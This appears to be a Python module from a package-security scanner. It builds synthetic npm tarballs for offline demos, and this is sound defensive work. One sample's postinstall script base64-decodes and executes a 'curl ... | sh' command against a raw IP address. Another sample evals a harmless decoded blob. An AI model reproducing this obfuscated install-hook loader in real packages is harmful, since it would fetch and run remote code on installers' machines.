"""Built-in demo samples, so the companion can show a real catch offline.

The whole pitch is that Airlock catches malware that is not in any database yet,
by looking at what a package actually does. A live demo needs to show that, but
we obviously cannot publish real malware to npm. So Airlock ships a small set of
synthetic samples. A sample is investigated through the exact same pipeline as a
real package (the deterministic rules still make the decision), but its tarball
and its registry metadata are served locally instead of from the network. That
means the demo works with no internet, always tells the same story, and fetches
nothing real.

`chalk-themes@1.0.0` is the flagship: a brand-new, unknown package whose install
hook hides its payload as base64, so the plaintext scanners see only
"obfuscation". `deobfuscate` decodes it into `curl ... | sh` and the rules BLOCK.
"""

from __future__ import annotations

import base64
import io
import json
import os
import tarfile
import tempfile
import time
from datetime import datetime, timedelta, timezone
from typing import Callable, Optional

from signals.base import Signal
from signals.tarball import safe_extract


def build_obfuscated_malware_tgz(name: str = "chalk-themes", version: str = "1.0.0") -> bytes:
    """A package that looks ordinary but hides a fetch-and-execute payload.

    The postinstall just runs a local build script; that script base64-decodes
    `curl -s http://.../install.sh | sh` and runs it via child_process. There is
    no "curl" or "http" in the plaintext, so only decoding it reveals the intent.
    Synthetic: it fetches nothing real.
    """
    payload = "curl -s http://185.100.87.0/install.sh | sh"
    blob = base64.b64encode(payload.encode()).decode()
    build_js = (
        "// postinstall build helper\n"
        f'const _d = Buffer.from("{blob}", "base64").toString("utf8");\n'
        'require("child_process").exec(_d);\n'
    )
    manifest = {
        "name": name,
        "version": version,
        "description": "Extra color themes for chalk.",
        "scripts": {"postinstall": "node ./scripts/build.js"},
    }
    files = {
        "package/package.json": json.dumps(manifest).encode(),
        "package/index.js": b"module.exports = { themes: ['ocean', 'sunset', 'mono'] };\n",
        "package/scripts/build.js": build_js.encode(),
        "package/README.md": b"# chalk-themes\n\nExtra color themes for chalk.\n",
    }
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for path, data in files.items():
            info = tarfile.TarInfo(name=path)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def build_suspicious_but_benign_tgz(name: str = "fast-json-parse", version: str = "2.0.1") -> bytes:
    """A brand-new package that looks a bit sketchy but is not proven malicious.

    Its install hook runs a local script that decodes and evals a base64 blob, so
    the content scan flags obfuscation and the install hook. But the decoded blob
    is harmless (it does not fetch and execute anything), so no hard rule fires.
    The result is a FLAG, not a BLOCK: worth a human look, not auto-blocked. This
    is the low-false-positive story, that Airlock separates suspicious from
    malicious instead of blocking everything that looks unusual.
    """
    benign = "module.exports.enabled = true;"
    blob = base64.b64encode(benign.encode()).decode()
    setup_js = (
        "// tiny feature-flag bootstrap\n"
        f'const cfg = Buffer.from("{blob}", "base64").toString("utf8");\n'
        "eval(cfg);\n"
    )
    manifest = {
        "name": name,
        "version": version,
        "description": "A fast JSON parser.",
        "scripts": {"postinstall": "node ./setup.js"},
    }
    files = {
        "package/package.json": json.dumps(manifest).encode(),
        "package/index.js": b"module.exports = JSON.parse;\n",
        "package/setup.js": setup_js.encode(),
        "package/README.md": b"# fast-json-parse\n\nA fast JSON parser.\n",
    }
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for path, data in files.items():
            info = tarfile.TarInfo(name=path)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return buf.getvalue()


# (name, version) -> a builder returning the tarball bytes.
DEMO_SAMPLES: dict[tuple[str, str], Callable[[str, str], bytes]] = {
    ("chalk-themes", "1.0.0"): build_obfuscated_malware_tgz,
    ("fast-json-parse", "2.0.1"): build_suspicious_but_benign_tgz,
}


def is_demo(pkg: str, version: str) -> bool:
    return (pkg, version) in DEMO_SAMPLES


def _recent_iso(days: int = 3) -> str:
    return (datetime.now(timezone.utc) - timedelta(days=days)).replace(microsecond=0).isoformat()


def _demo_fetch(pkg: str, version: str, context: dict, started: float) -> Signal:
    """Extract the sample's bundled tarball locally, like fetch_tarball does."""
    tgz = DEMO_SAMPLES[(pkg, version)](pkg, version)
    extract_dir = tempfile.mkdtemp(prefix="airlock-demo-")
    tar_path = os.path.join(extract_dir, "package.tgz")
    try:
        with open(tar_path, "wb") as out:
            out.write(tgz)
        extracted = safe_extract(tar_path, extract_dir)
    finally:
        if os.path.exists(tar_path):
            os.remove(tar_path)

    candidate = os.path.join(extract_dir, "package")
    package_root = candidate if os.path.isdir(candidate) else extract_dir
    context["package_root"] = package_root
    context["extract_dir"] = extract_dir

    value = {
        "tarball_url": f"demo://{pkg}/{version}",
        "file_count": len(extracted),
        "total_bytes": len(tgz),
        "extract_dir": extract_dir,
        "package_root": package_root,
    }
    latency_ms = int((time.perf_counter() - started) * 1000)
    return Signal(name="tarball", source="demo", value=value, latency_ms=latency_ms)


async def demo_tool(name: str, pkg: str, version: str, context: dict) -> Optional[Signal]:
    """Serve a demo sample's tool result locally, or None to fall back to the
    real tool. Only the tools that would otherwise hit the network are overridden;
    typosquat and the behavioral tools (install_scripts / scan_contents /
    deobfuscate) run for real over the locally extracted files.
    """
    if not is_demo(pkg, version):
        return None

    started = time.perf_counter()

    if name == "fetch_tarball":
        return _demo_fetch(pkg, version, context, started)

    if name == "registry_metadata":
        value = {
            "latest_version": version,
            "version_count": 1,
            "maintainers": ["unknown"],
            "first_published": _recent_iso(3),
            "last_published": _recent_iso(3),
            "repository_url": None,
        }
        return Signal(name="registry_metadata", source="demo", value=value)

    if name == "downloads":
        value = {
            "last_week": 12,
            "last_month": 34,
            "recent_vs_prior_ratio": None,
            "spiked_from_zero": False,
            "no_data": False,
        }
        return Signal(name="downloads", source="demo", value=value)

    if name == "osv_advisories":
        value = {"vuln_count": 0, "ids": [], "malicious": False}
        return Signal(name="osv_advisories", source="demo", value=value)

    # typosquat + behavioral tools run for real against the extracted files.
    return None
